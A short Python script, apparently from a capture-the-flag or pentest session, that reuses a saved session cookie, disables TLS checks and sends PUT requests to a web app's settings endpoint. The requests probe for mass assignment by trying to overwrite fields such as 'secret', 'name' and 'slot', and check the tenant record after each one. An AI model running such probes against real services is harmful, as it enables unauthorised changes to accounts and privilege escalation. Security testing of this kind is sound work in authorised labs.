import re, json, requests, urllib3
urllib3.disable_warnings()
BASE="https://floor-plan-dabf93cbcbe1.136-85-90-197.sslip.io"
cj=open("/tmp/opencode/fp/cj.txt").read(); m=re.search(r'tariff\s+(\S+)', cj)
s=requests.Session(); s.verify=False; s.cookies.set("tariff", m.group(1))
def me():
    r=s.get(BASE+"/api/me", timeout=20); 
    try: return r.json()
    except: return {"status":r.status_code,"t":r.text[:120]}
def putset(obj):
    r=s.put(BASE+"/api/me/settings", json={"settings":obj}, timeout=20)
    try: return r.status_code, r.json()
    except: return r.status_code, r.text[:150]
print("baseline:", json.dumps({k:v for k,v in me()['tenant'].items() if k!='table'})[:300])
for obj in [
  {"cur":"USD"},
  {"slot":0},
  {"secret":"pwn"},
  {"name":"platform"},
  {"table":[1,2,3]},
  {"inputs":["x: 0..1"]},
  {"rule":{"proof":"x"}},
  {"settings":{"cur":"X"}},
  [],
  "string",
  {"cur":"EUR","slot":0},
]:
    print("\nPUT", obj, "->", putset(obj))
    print("  me:", json.dumps({k:v for k,v in me()['tenant'].items() if k!='table'})[:300])
